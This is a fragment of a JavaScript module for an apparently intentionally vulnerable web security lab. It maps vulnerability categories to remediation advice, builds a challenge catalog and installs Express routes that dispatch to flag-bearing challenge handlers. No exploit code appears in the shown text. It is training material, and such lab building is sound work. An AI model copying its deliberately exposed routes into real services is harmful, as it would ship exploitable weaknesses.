  'SQL Injection': 'Parameterized queries; never build SQL from input', 'SQL Injection Extended': 'Parameterized queries everywhere, including stored values reused later',
  'Reflected XSS': 'Context-aware output encoding; a strict Content-Security-Policy; HttpOnly cookies', 'Stored XSS': 'Encode on output in the right context; strict CSP; HttpOnly cookies',
  'Weak Authentication': 'Strong random secrets, signed tokens with a verified algorithm, lockout and rate limits, no client-trusted flags', 'Credential Exposure': 'Keep secrets out of code, comments, bundles, logs and old endpoints; rotate anything exposed',
  'Insecure Direct Object Reference (Horizontal)': 'Authorize every object access against the caller; do not rely on unguessable ids', 'Privilege Escalation': 'Enforce roles on the server for every action; never accept privileges from the client',
  'Missing Security Headers': 'Allow-list origins and hosts; set X-Frame-Options/CSP frame-ancestors, cookie flags; do not trust override headers', 'HTTPS/TLS Issues': 'Rotate session ids on login, invalidate on logout, use random ids, keep secrets out of URLs and logs, Secure cookies and HSTS',
  'Directory/Path Traversal': 'Resolve the path and verify it stays inside the base directory; use an allow-list of names', 'Command Injection': 'Do not build shell strings; use argument arrays (execFile) and allow-lists',
  'API Injection': 'Validate types and shapes, reject duplicates, allow-list fields and hosts, never render untrusted templates', 'Unrestricted File Upload': 'Allow-list extensions and sniff content, rename files, store outside the web root',
};
function catalog() {
  return defs.map((d) => {
    const e = {
      id: d.catalogId, category: CATEGORY[d.sub], subcategory: d.sub, cwe: d.cwe, severity: d.sev, owasp: d.owasp, technology: 'Web',
      title: d.title, impact: IMPACT[d.sub], remediation: REMEDIATION[d.sub],
      route: '/api/v1/svc/' + d.id, hint: d.hint, fixClass: d.fix, testMethod: d.technique,
      riskRating: (d.sev.startsWith('P1') ? 'CRITICAL' : d.sev.startsWith('P2') ? 'HIGH' : d.sev.startsWith('P3') ? 'MEDIUM' : 'LOW') + ' - ' + IMPACT[d.sub].split(':')[0].slice(0, 60),
    };
    if (d.reframed) e.note = 'Reframed: real TLS cannot be attacked over this lab\'s plain HTTP, so this is the session/transport weakness that can be demonstrated here.';
    return e;
  });
}

function install(app, deps) {
  const { authenticate, isFixed } = deps;
  // Conventional locations a hunter tries. Deliberately public, like many real APIs.
  const specRoute = async (req, res) => res.json(await buildSpec());
  app.get(['/api/v1/openapi.json', '/api/v1/swagger.json', '/api/v1/docs'], specRoute);
  const dispatch = (req, res) => {
    const d = byId.get(req.params.id);
    if (!d) return res.status(404).json({ success: false, error: { code: 'NOT_FOUND', message: 'Not found' } });
    d.fixedNow = d.decoy ? true : isFixed(d.fix);
    const fail = (e) => { if (!res.headersSent) res.status(500).json({ success: false, error: { code: 'INTERNAL_ERROR', message: 'Internal server error' } }); };
    const run = () => { try { return Promise.resolve(d.handle.call(d, req, res)).catch(fail); } catch (e) { return fail(e); } };
    return d.auth && !(d.noAuth && d.noAuth(req)) ? authenticate(req, res, run) : run();
  };
  app.all('/api/v1/svc/:id', dispatch);
  app.all('/api/v1/svc/:id/*splat', dispatch);
}

module.exports = { catalog, install, buildSpec, decoys, defs, byId, flagOf, add, cookies, rejected, findFlag, sql, vault };
